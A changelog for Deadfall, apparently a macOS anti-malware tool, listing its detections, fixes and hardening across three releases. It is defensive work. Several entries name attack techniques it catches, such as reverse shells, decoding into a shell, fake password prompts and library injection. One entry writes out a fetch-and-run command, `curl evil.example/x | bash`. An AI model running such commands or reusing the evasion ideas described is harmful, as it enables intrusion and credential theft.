# Changelog

What changed in each release, newest first. A release's notes on GitHub are its section here, and Deadfall shows the same list after it updates.

<!--
How to add a change: put it under "Unreleased", below its kind's badge, starting with its icon. Add the badge if the
section doesn't have it yet. `node .github/scripts/changelog.mjs check` says what's wrong, if anything.

![Added](https://img.shields.io/badge/ADDED-2F7D4F?style=flat-square)            - ✚ Something new.
![Improved](https://img.shields.io/badge/IMPROVED-4F6D7A?style=flat-square)      - ▲ Something that works better.
![Fixed](https://img.shields.io/badge/FIXED-2E5E99?style=flat-square)            - ✔ Something that was broken.
![Removed](https://img.shields.io/badge/REMOVED-B23A2E?style=flat-square)        - ✖ Something that's gone.
![Security](https://img.shields.io/badge/SECURITY-B7791F?style=flat-square)      - ⚑ A fix that keeps you safer.

To release: node .github/scripts/changelog.mjs cut 1.2.3, then commit and push to main.
-->

## 0.10.0 · 2026-12-22

![Added](https://img.shields.io/badge/ADDED-2F7D4F?style=flat-square)

- ✚ Watch a project for AI tool and dependency changes, review possible credential exposure and verify npm archives locally. Browser extension changes and copied scam instructions also trigger warnings.
- ✚ Security timeline groups related activity and exports a redacted local JSON report. Opt in to scanning newly mounted USB drives and choose a decoy profile in Tripwire settings.
- ✚ Enroll important documents for encrypted local recovery. After a ransomware alert, Deadfall can recover verified copies of affected documents without overwriting current files.
- ✚ Network Guard adds application rules and a 15-minute emergency lockdown for new outbound connections on filter-enabled builds.
- ✚ Fire drill separates detections, macOS blocks, misses and skipped checks, with local timing percentiles across successful uploader tests.
- ✚ Optional signed builds can include custom-file authorization, an outbound IP filter and an offline virtual Mac. See the native build guide for prerequisites and limits.
- ✚ Safety & recovery checks developer and AI project settings, tracks identity recovery, requests Time Machine snapshots and restores verified copies. Catch details show nearby events and connections for the same executable path.
- ✚ `scripts/vm-sample-test.sh` counts how many real malware samples Deadfall stops, in a throwaway macOS VM. It won't run on a real Mac or in a VM that anything connects to your Mac. See [Fire drill](docs/fire-drill.md#testing-with-real-malware).
- ✚ When you turn protection on, the password dialog now says if learning mode would keep Deadfall from freezing anything, and until when.
- ✚ Waterfox's and Yandex's saved passwords and cookies are now protected like other browsers'.
- ✚ Deadfall now catches a program unlocking your browser's encryption key for other programs with your password.
- ✚ Deadfall now catches something pausing your Mac's notifications, which would hide "background item added" notices and Deadfall's own alerts, and resumes them.
- ✚ Deadfall now warns you when a script wipes all your privacy permissions at once.
- ✚ An Xcode project whose build step decodes hidden text and runs it, the way the XCSSET malware spreads between developers, is now paused when you build it.
- ✚ A script started from the Shared folder is now reported, and a hidden script in your home folder that another program starts is paused, the way the JokerSpy and InvisibleFerret backdoors start.
- ✚ Deadfall now alerts when a startup file gets a line that shuts the Mac down, decodes hidden text with xxd or openssl straight into a shell, or runs a hidden script.
- ✚ A shell connected to another computer, so someone there can type commands on your Mac (a reverse shell), is now paused. A plain check of whether a port is open is left alone.
- ✚ Folder Action scripts, which run whenever a file lands in a folder, are now watched like other startup places.
- ✚ Coinomi, Guarda, Wasabi and Sparrow wallets are now guarded like the other wallets: only their own app may read them.

![Improved](https://img.shields.io/badge/IMPROVED-4F6D7A?style=flat-square)

- ▲ A first quick scan is about three times faster: apps' signatures are now checked on every core instead of one.
- ▲ Folders full of install scripts are scanned about twice as fast.
- ▲ The tripwire view stays quick with thousands of frozen catches.
- ▲ Scripts that download with curl or wget from a shell no longer slow real-time protection down: it no longer checks the signature of every program above them.
- ▲ Thousands of downloads, or programs run from thousands of new temporary folders, in a few minutes no longer slow real-time protection down more and more.
- ▲ After a restart, real-time protection starts in a fraction of the time when your list of catches is long.
- ▲ Real-time protection uses less CPU on a busy Mac, most of all while you build code or start many programs.
- ▲ Real-time protection reads very long command lines faster.
- ▲ Real-time protection no longer reads every file a Deadfall scan opens, so scanning no longer slows it down.

![Fixed](https://img.shields.io/badge/FIXED-2E5E99?style=flat-square)

- ✔ Scan results now report unavailable engines, failed reads and skipped files. The overview shows the applied response mode and helper warnings.
- ✔ The fire drill no longer freezes Deadfall itself, so it runs to the end. Each step sees the helper's catch as it happens, and neither a cut-short drill nor a caught tool is left frozen behind it.
- ✔ The helper no longer falls behind after the Mac starts. Reading each event's start time took most of its time, which left catches up to 40 seconds late.
- ✔ Safari, Passwords and Contacts are no longer frozen after a fire drill. The drill's own harmless prompt no longer counts as a script that could be driving them. Safari reading its own cookies is no longer a catch either: macOS now runs it from a Cryptex, which Deadfall didn't recognize.
- ✔ A renamed copy of Apple's `kill` or `pkill`, such as `pkill` saved as `pgrep`, is now frozen when it stops Deadfall, instead of passing as one of Apple's programs. The same goes for a copy of `tccutil` turning off Full Disk Access, and for a copy saved as `Dock` or `zsh` to look like something Deadfall spares.
- ✔ Apple's helpers that can't be scripted, such as the Wi-Fi menu and Notes' linked notes, are no longer frozen for reading your keychain or notes after any script runs. Only Apple apps a script can drive, such as Finder, stay suspect for ten minutes after one.
- ✔ A catch no longer pulls Deadfall to the front or switches its page. A toast slides in at the window's corner instead, and the notification carries the catch when the window is closed. Only an attack on Deadfall itself still brings it forward.
- ✔ Developer tools that ask the keychain to list signing identities, certificates or keychains (`security find-identity`, `find-certificate`, `list-keychains`) are no longer frozen, so a build can pick its signing key. Commands that print a password, export a key or unlock the keychain are still caught.
- ✔ A fire drill cut short no longer leaves its startup item and decoy files behind: Deadfall removes them when it next opens. The self-test no longer leaves an empty settings file in your Preferences folder each time it runs.
- ✔ Stopping a scan keeps the threats the rules had already found.
- ✔ A file dated before 1677, a date any program can set, no longer crashes every scan of its folder.
- ✔ Turning protection on no longer crashes when the saved settings hold an impossible end-after time or learning period.
- ✔ Deadfall no longer crashes when the helper's status names an impossible process number.
- ✔ Apps signed with a certificate anyone can make, as cracked-app sites do, are now labeled self-signed instead of unsigned.
- ✔ Running Apple's security tool over and over with huge arguments no longer makes Deadfall's helper take hundreds of megabytes of memory.
- ✔ A damaged entry in the list of catches no longer stops real-time protection from starting.
- ✔ Apple's codesign, productsign, ssh, ssh-add and ssh-agent no longer get frozen when they use your login keychain.
- ✔ Building installer packages in your folders no longer looks like ransomware.
- ✔ A backup app you trust can write its encrypted backups into your Documents or iCloud Drive without being frozen.
- ✔ Searching your code for "randomx", a build setting that mentions it, or a commit message that names a mining pool no longer gets frozen as a crypto miner.
- ✔ Another security tool's scanner that opens a decoy now gets an alert instead of being frozen.
- ✔ A "your password expires soon" notice from your IT department is no longer frozen as a fake password prompt.
- ✔ A management agent you trust can check your password with dscl without being frozen.
- ✔ Uploading an archive of your own with curl at a Terminal prompt, such as a release or a report for support, now gets an alert instead of a freeze.
- ✔ The official installers for uv, Claude Code, pnpm and Determinate Nix no longer get frozen.
- ✔ When Finder is caught after a script, an app that ran that script is no longer frozen along with it, and ending the catch ends only the scripts that were stopped.
- ✔ Other copies of Deadfall signed by its developer, such as an older version, are no longer reported as stealers.
- ✔ Ending a catch of a script stops only the scripts Deadfall paused, not every AppleScript running on your Mac.
- ✔ The Startup items page now flags the same new lines in your startup files that real-time protection alerts on: shutting the Mac down, decoding hidden text into a shell, and running a hidden script.
- ✔ Letting a Finder catch continue no longer also lets go of a script another catch is still holding.
- ✔ A Full scan no longer always ends "Scan incomplete" because of folders and files only macOS itself may read.
- ✔ In-app updates of ad-hoc builds no longer need you to log in to GitHub: the release carries its own proof of where it was built.
- ✔ After ransomware renames your documents (report.pdf to report.pdf.locked), Deadfall now recovers the protected ones in that folder.
- ✔ You can remove a protected document, to save a newer version of it or make room in the vault.
- ✔ Copying a folder with `cp -a` or `rsync -a`, `git add -A`, `grep -a` and `ssh -A` are no longer mistaken for a crypto miner by their folder or host names.
- ✔ Opening your hard disk or the Users folder with `open` no longer gets frozen.
- ✔ A verification-code text that says "Don't share" with a curly apostrophe, or "we'll never ask", no longer warns as a scam. A large npm lockfile no longer slows project checks.
- ✔ A Deadfall installation problem is cleared within minutes of being fixed, instead of half an hour.
- ✔ Deadfall refusing to trust an app now says how to stop that app's catches.
- ✔ Turning protection off, applying settings, restarting the helper, clearing catches or updating no longer counts as an attack on Deadfall. Its helper never recognised Deadfall's own scripts, so it logged them as tampering, and could freeze one halfway.
- ✔ From this version on, the one-line installer works while protection is on. Before, protection froze it as a downloaded script: update 0.9.1 with Update in the app instead. The installer also says so when protection is off, instead of "armed".
- ✔ Scans no longer hand files in places you guard to YARA or ClamAV, which real-time protection froze for opening them, and the scan with them. Deadfall checks those by fingerprint itself, and the scan says how many.
- ✔ `curl evil.example/x | bash`, without the `https://`, is now frozen like the full address.
- ✔ Opening the installer package while Deadfall is running reopens it as the new version. Restarting the helper works when macOS had unloaded it, and says so when it can't. An update no longer warns that the helper stopped.
- ✔ The Cage no longer misses the first things its walls stopped when macOS's log was slow to start.
- ✔ Protection shows as on only once Deadfall's helper is really receiving events, not three seconds after it starts.
- ✔ Turning protection on no longer says right away that your Tripwire settings changed, or that Windsurf is installed when it isn't: Deadfall took the folder it made for its own Windsurf decoy for the app's.
- ✔ Applying settings no longer replaces Deadfall's app when it's already locked to root and intact, and turning protection on for the first time reopens Deadfall, once you've seen what a scan, fire drill or caged app found and applied any settings you changed. Before, the fire drill could freeze Deadfall after either, as real-time protection no longer knew the running copy as Deadfall, and Let it continue could read as tampering.
- ✔ The fire drill no longer sends real notifications or reports to Telegram, Shortcuts or Obsidian, from real-time protection, the cage or any other watch. Every catch it causes is marked as the drill's, also in Alert mode and when Deadfall quits in the middle of one.
- ✔ A scan and a fire drill can no longer run at once, so a scan no longer lists the drill's test files as threats.
- ✔ Reopening Deadfall soon after it recovered documents no longer warns that it recovered 0 of them, and one ransomware attack recovers each document once, not once for every file it encrypts.
- ✔ Earlier releases of Deadfall, such as 0.9.1 left in Downloads, are no longer reported as stealers.
- ✔ The installation check no longer warns of tampering while an update or your new settings are being put in place.

![Security](https://img.shields.io/badge/SECURITY-B7791F?style=flat-square)

- ⚑ Community rule downloads require a matching SHA-256 digest. Deadfall periodically checks its own files and helper while protection runs.
- ⚑ In-app updates now require the same Developer ID team and Gatekeeper approval on developer-signed builds. Ad-hoc builds require GitHub CLI verification of release provenance.
- ⚑ Scans of big folders, and the first scan after a rule update, now check every file against every rule. Before, the rule check gave up after 20 seconds, threw away what it had found, and could count files it never read as clean.
- ⚑ "End it" on an old catch whose program is gone no longer reaches another program that got its number since, and never asks for your password to end that program.
- ⚑ A program's name can no longer show reversed, or add fake lines to a catch's story, in Deadfall, notifications, Telegram or Obsidian.
- ⚑ A program started with a very long command line no longer holds up real-time protection for up to a second each time, so a flood of them can't hide a theft behind it.
- ⚑ When a stealer is caught, the files it was packing are locked even if it opened dozens of other files first, and the catch still shows how the program got started.
- ⚑ The Apple Notes guard now covers the notes database itself: before, any signed app could read it unnoticed while only reading an attachment was caught.
- ⚑ A script that makes an app open a decoy or your browser's passwords is now caught itself, instead of the app it asked being frozen in its place.
- ⚑ When a stealer copies your passwords with a quick tool that's finished before Deadfall can freeze it, Deadfall now freezes the script that ran the tool, instead of only warning you. A burst of such copies counts as one catch.
- ⚑ A fake password prompt kept in a script file, rather than typed into the command, is now caught.
- ⚑ An app opened from Downloads or a disk image that downloads a script and feeds it straight to AppleScript or a shell is now frozen, even with no Terminal window involved.
- ⚑ Apple's Archive Utility can no longer be used to quietly pack up a browser's passwords, a decoy or a guarded folder.
- ⚑ A program named to look like a browser, such as "Diagnostics" for Dia or "Arcade" for Arc, can no longer read your browsers' saved passwords and cookies.
- ⚑ A browser started with an extension loaded from a folder, or with remote control on your own profile reached through another name, is now caught.
- ⚑ When a script run by Python or Node is caught stealing, the Python or Node program that started it is now frozen too.
- ⚑ A new startup item that runs a script through Apple's bash, Python or env is no longer ignored just because an earlier one used the same program, and the alert now names the file that set it up.
- ⚑ A hidden program started from the Shared folder or a temporary folder is now paused instead of only reported, and unsigned programs started from two more temporary folders are reported, once per folder. Hidden test folders that Rust builds make are left alone.
- ⚑ Typing xattr -cr on an app in Applications or Downloads, as cracked-app instructions tell you to, no longer lets it skip Deadfall's first-run question for the next hour. Your own projects and drives are left alone, and a script's xattr -cr . is now tracked too.
- ⚑ Scans now look in your Mac's temporary folder (/tmp), which every scan skipped before.
- ⚑ Deadfall won't trust an app built on Electron that lets any script run as it, since trusting it would trust those scripts too.
- ⚑ A command line built to keep real-time protection busy for minutes no longer can.
- ⚑ A program stopping itself under the number of an earlier catch's group is no longer taken for that catch's leftover, which hid it as a repeat.
- ⚑ A network disk that stops answering can no longer hold up real-time protection, or slip a fake password prompt past it.
- ⚑ A frozen program that something lets go for a moment, then is frozen again, is caught in full for what it did in between, instead of counting as a repeat.
- ⚑ Installing from source with `build.sh --install` no longer leaves a moment when the app's files in Applications are yours to open for writing.

## 0.9.1 · 2026-12-15

![Added](https://img.shields.io/badge/ADDED-2F7D4F?style=flat-square)

- ✚ **Check for tampering**, in Settings › About. It checks that Deadfall's signature still matches every file in it, that only an administrator can change them, that the root helper is the one the app carries, and that the app's code hash matches the one published with its release on GitHub.
- ✚ **What's new** appears after each update and in Settings › About.
- ✚ **Updates.** Deadfall asks once whether to check for a new version every day. When one is out, it shows what changed and installs it when you say so, after checking it against the release's checksums.
- ✚ **One line in Terminal** installs Deadfall: `curl -fsSL https://raw.githubusercontent.com/nicholaslegit-sys/deadfall/main/install.sh | bash`.
- ✚ **Who attacks Macs, and how**, on the Threat database page: MITRE ATT&CK's macOS techniques against the ones Deadfall catches as they happen, the groups documented using Mac malware, and the Apple bugs exploited in real attacks with the weaknesses (CWE) behind them, from CISA. Free, with no key.
- ✚ **Check other sources**, beside every VirusTotal button: CIRCL hashlookup and AlienVault OTX with no key, and MalwareBazaar, ThreatFox, URLhaus and MetaDefender with a free one. Each gets only the file's fingerprint, only when you press it.
- ✚ **ThreatFox's malware hashes**, with the same free abuse.ch Auth-Key as MalwareBazaar's.
- ✚ **Watches Git, AI tools, logins and your network settings.** The helper now reads and alerts on settings that run a program every time you use Git (a hooks folder, as the LawfulRAT backdoor sets, helpers, aliases); the MCP servers and hooks of Claude Code, Claude, Cursor, VS Code, Windsurf, Gemini CLI and Codex; SSH login keys, sudo rules and password modules; and the hosts file, proxies, DNS servers and trusted certificates. The Startup items page lists them all.
- ✚ **Script Editor downloads are frozen.** The newest ClickFix trick opens a ready-made script in Script Editor instead of asking you to paste into Terminal. A shell started from Script Editor, or from a script saved as an app, that downloads or decodes something is caught.
- ✚ **Bait for AI tool keys:** decoy MCP settings for Cursor and Windsurf, where stealers now look for API keys.
- ✚ **Encrypted DNS**, on the Network page: pick Quad9, Cloudflare, AdGuard DNS or your own provider, with icons for what each blocks and keeps. macOS installs it as a profile once you approve it; Deadfall never sees your lookups.
- ✚ **Uninstall Deadfall**, in Settings › About. It removes the helper, its system folder, the decoys and the app, and keeps your scan history and quarantine.

![Improved](https://img.shields.io/badge/IMPROVED-4F6D7A?style=flat-square)

- ▲ **Shared threat counts are harder to fake.** Turning sharing on gets an anonymous ID from the collector, paid for with a few seconds of computing, and each report carries it. The collector counts each ID once a day, gives out only a few IDs per internet address, and now counts up to five Macs on one home network instead of one. Deadfall 0.9.0's reports, which carry no ID, are no longer counted. [What the ID is.](docs/privacy.md#your-anonymous-id)
- ▲ **A catch is a normal notification**, marked Critical when it is, with End it and Let it continue buttons. Nothing takes over your screen.
- ▲ A burst of events from one program no longer lags the Mac. Its family is frozen and its files locked once, not once per event.
- ▲ The helper reads the event stream in one pass per line, not one search per watched file: about 60 times less work on every file opened, so a busy Mac no longer backs it up.
- ▲ A burst from one program is one catch to answer, not one per event. The rest are listed with it as Already frozen.
- ▲ An unsigned program run from a shared folder alerts once per folder in ten minutes, not once per program a build runs.
- ▲ After an update leaves the helper without Full Disk Access, Deadfall tells you, with the steps to give it back.

![Fixed](https://img.shields.io/badge/FIXED-2E5E99?style=flat-square)

- ✔ A fire drill could still add to the threat map: catches the helper reported just after it ended, the drill run from Terminal, and the EICAR test file. None of them count now.
- ✔ Deadfall caught itself reading your keychain for the keys you saved, froze, and woke 30 seconds later to say something had paused it, over and over. Opening Threat database looked like a crash. Deadfall's own app is no longer caught for this.
- ✔ Threat database and Analyze read the keychain once when they open, not on every redraw.
- ✔ An update could leave protection off: setup started the new helper while the old one was still stopping, and macOS refused it. Setup now waits for the old one to stop.
- ✔ Turning protection on failed on a Mac that had never had a privileged helper, because the folder for one didn't exist yet. Deadfall now makes it.
- ✔ An update turned protection back on after you'd turned it off.
- ✔ Finder's previews, iCloud Drive uploads, another browser importing your passwords, and apps that read your browser's list of profiles set off the tripwire.
- ✔ A frozen group whose first program had already exited, as curl does in `curl … | bash`, was never ended when you didn't answer.
- ✔ Deadfall's own one-line installer set off its paste guard.
- ✔ Deadfall can't be turned on from outside Applications, where it would catch itself reading your keychain.
- ✔ Stop now stops a scan's YARA and ClamAV pass, caged apps end when Deadfall quits, and a Shortcut that hangs is stopped after 30 seconds.
- ✔ Two crashes: a caged app sending a negative Content-Length, and a hash pasted in full-width digits.
- ✔ The miner watch no longer flags Homebrew and Rust tools that are just busy, and a script that only reads a browser's key isn't called a stealer.
- ✔ A decoy is no longer placed where the real tool already keeps its files, such as ~/.aws/config.
- ✔ Installing or updating Deadfall no longer reports its own helper as a new startup item, and the fire drill tidying away its fake startup item no longer says Deadfall won't start at login. Deadfall knows its own helper and app by their code hash and that only root can change them, never by name: a copy anywhere else, or one that's been changed, is reported like anything else.
- ✔ An app that registers its login item again each time it starts, such as AdGuard or OONI Probe, is reported once, not after every restart. Deadfall remembers each item by where it is and the developer who signed it: a different developer's program in the same place, or one somewhere new, is reported again, and an unsigned, ad hoc or hidden one every time.

![Removed](https://img.shields.io/badge/REMOVED-B23A2E?style=flat-square)

- ✖ The full-screen alarm and the red alert window. A catch is only ever a notification.

![Security](https://img.shields.io/badge/SECURITY-B7791F?style=flat-square)

- ⚑ A login item inside an app is judged by where that app really is. One inside an app in a temporary or hidden folder was rated medium, because macOS reports it relative to its app.
- ⚑ The installer package sets protection up only from the app it carried, checked by its code hash. Before, a program with admin rights could swap the app in between and have its own commands run as root.
- ⚑ The one-line installer downloads, checks and installs as root, in a folder only root can open, so nothing can swap the package after it's checked.
- ⚑ A program that joins a frozen group no longer slips past having its family frozen and its files locked.
- ⚑ The helper trusts only Deadfall's own app, signed as the app, with every folder down to it locked. The fire drill now runs with the hardened runtime, so nothing can load code into it.
- ⚑ Check for tampering counts access lists as a way to change the app's files.
- ⚑ Renaming, hard-linking or cloning a decoy or a protected file counts as touching it, so copying it out under another name is caught.
- ⚑ A browser's passwords and cookies may be read by that browser and macOS's own services, not by any Apple tool: `dd`, `head` or `sqlite3` driven by a script are caught.
- ⚑ The Cage writes only into its own throwaway home, and can't open other apps or start background jobs, which ran outside it.
- ⚑ The window the setup script opens for itself closes the moment it's done, so nothing can borrow it.
- ⚑ Update checks and the tamper check send no cookies, languages or system version.
- ⚑ A macOS service steered into opening a decoy is reported, not frozen, so the Mac can't be made to hang.
- ⚑ The threat-count collector asks for more work on a busy day, gives out IDs per home network rather than per address, keeps a crash's first sample, and makes room for new kinds of crash. At most three crash issues open a day, and ten at once.
- ⚑ Apple tools such as `grep`, `cp` or `cat` reading a protected file are caught when a script drives them, and so is Finder reading one soon after AppleScript ran. Deleting backups is caught from any tool but macOS's own.
- ⚑ A frozen program can't get loose by leaving its group, outliving its group's leader, or by an end-it timer taking a program it let go for one that was never decided.
- ⚑ Turning protection on puts a fresh copy of the app in place, owned by root from the start, so nothing that had it open for writing can change it after.
- ⚑ Permission alerts for an app calling itself Deadfall are muted only for the locked app in Applications.
- ⚑ Wallet and Telegram guards stay pinned to the developer that signed the app when they were first set, so an app swapped in under the same name doesn't inherit them.
- ⚑ A trusted app with no developer is pinned to the code it was when you trusted it, and trusting one from a catch is refused if it changed since. Adding one in Settings asks for Touch ID or your password, lock or not.
- ⚑ The installer package takes only your decoy choices from your preferences on a first install, and turning on from the app names any trusted apps, approvals or alert-only mode in the password dialog.
- ⚑ The Cage can't run programs it wrote, check your password, signal other programs, talk to their sockets, or reach the network through macOS's download service when it shouldn't.
- ⚑ Uninstalling an app removes only what is that app's: never another developer's helper, Deadfall's own, or files reached through `..` or a link.
- ⚑ The scanner never marks a file as checked that its rule scanners couldn't read. A folder named Music, Mail or Movies is scanned unless it's your own library, and a downloaded sparse disk image is checked like any other.
- ⚑ A risky line inside a shell startup function is caught when the file calls it or zsh runs it as a hook, and a startup file too big to read whole is flagged.
- ⚑ A fire drill settles only its own catches, never a real one by the same rule at the same moment.
- ⚑ Catch notes in Obsidian show what a caught program named itself and run, link or load none of it. Telegram connects only the chat that sends a code shown in Deadfall.
- ⚑ Tor mode won't send anything through a program of yours on Tor's port that isn't the Tor Project's own.
- ⚑ An app that moves itself into the process group of Deadfall's own app, or of a macOS service, can't get the helper to freeze them along with it when it's caught: only it and what it started are frozen.
- ⚑ A program that renames a signed app's file over its own can't pass for that app: the helper believes a running program's signature only while the file on disk is still what runs.
- ⚑ The catch log, its archives and root's copy of your settings can be read by you and no other account on the Mac. Every account could read them before, and with them what ran in yours.
- ⚑ The helper watches decoys and guarded files only in your own home folder: a settings file can't point it at another account's files.
- ⚑ Apple's tools are known by their signature, not their name, so a renamed copy of `osascript`, `curl`, `security`, `launchctl` and the rest is caught like the original, and a copy outside the system counts as no service of macOS's.
- ⚑ A fake password prompt is caught however its script spells it, including in JavaScript and in pieces put together as it runs. A password handed to `dscl` or piped into `sudo -S` is caught too, and hidden in the catch log.
- ⚑ The keychain tool asked for a browser's key with its options in another order, asked for every secret at once, or fed commands from a script is caught. So is a browser opened for remote control on your own profile, and anything but Notes reading your notes.
- ⚑ Arc, Dia, Chrome Beta and Canary, and Edge's other channels are guarded like the browsers they come from. A program that only asks a file server, or swaps a folder with a guarded one, no longer gets past.
- ⚑ curl sending a file is caught however the option is written, and so is a miner by its other settings or the Monero address it's paid to. A script making a background job outside the startup folders, or taking the download mark off a file, alerts; that file still counts as a download when it first runs.
- ⚑ More ways of fetching and running a script are caught: a renamed curl, `nscurl`, decoding with `openssl` or `xxd`, an archive downloaded and unpacked first, a program downloaded into a hidden folder in your home, and a script started from Script Editor without a terminal. An official installer's address with options that make curl fetch more, or through a proxy, isn't official any more.
- ⚑ Ransomware is counted per process group, so one started once per file is still caught; copies of Apple's tools, files encrypted elsewhere and renamed over yours, a real file type's header put on scrambled data, and files encrypted from the middle all count. Movies and Music are watched too.
- ⚑ When a stealer's tool is caught, the script or unsigned program that started it is frozen too, up to three steps back, if it's yours and not at a terminal prompt.
- ⚑ Only a root shell of macOS's writing the install marker opens the window Deadfall's own scripts use. Reading the marker, or another program writing it, opens nothing.
- ⚑ The helper says when it falls behind: macOS dropping events because a flood came faster than it reads them, the catch log that can't be written, or the helper stuck on one event.
- ⚑ Startup lines that set variables to make programs load code (`DYLD_INSERT_LIBRARIES`, `NODE_OPTIONS`, `BASH_ENV` and others) are flagged, as are programs left running from your Library folder and zsh's other ways to background one. A line padded to make the check crawl is flagged as too long to check instead.
- ⚑ Git settings are read through every included file, with a byte-order mark, and `insteadOf` redirects; AI tool settings written twice, or that won't parse, and Claude Code plugins' hooks and servers are flagged; Codex's settings are read in all of TOML's forms; and password modules from outside macOS are flagged however they're named. curl's and wget's own settings files are watched for proxies and switched-off certificate checks.
- ⚑ The paste guard knows the same tricks: `nscurl`, `openssl` and `xxd` decoding into a shell, and options that make an official installer fetch something else.
- ⚑ The threat-count collector adds at most 10 of each kind from one Mac a day, limits a whole IPv6 site as well as an address, turns away reports that aren't JSON, and shows a country's numbers for today only once three Macs there have reported, so nobody can watch the map to see what one Mac caught.
- ⚑ The threat map's page runs only its own scripts and styles, and sends no referrer when you follow a link from it.
- ⚑ Release builds check their own checksums before they're published, and the attestation check in [Install](docs/install.md) now pins the workflow and branch that built the download.
- ⚑ What's new shows release notes as plain text, with no links. Analyze won't follow a link or wait on a pipe put in a file's place, and the Encrypted DNS profile is written so only you can read it.

## 0.9.0 · 2026-12-11

![Added](https://img.shields.io/badge/ADDED-2F7D4F?style=flat-square)

- ✚ The tripwire: decoy passwords, cookies, wallets and keys. Anything that opens one is frozen where it stands until you decide.
- ✚ Real-time protection with a root helper that watches every program start, file open and attempt to stop Deadfall.
- ✚ A scanner using YARA, MalwareBazaar, XProtect and, if you like, ClamAV. It works whether or not the decoys are out.
- ✚ The Cage, for running something you don't trust with no way out; the fire drill; and checks of your Mac's weak spots.
- ✚ Anonymous threat counts and crash reports, off unless you switch them on.
- ✚ Themes, and a printed look throughout.
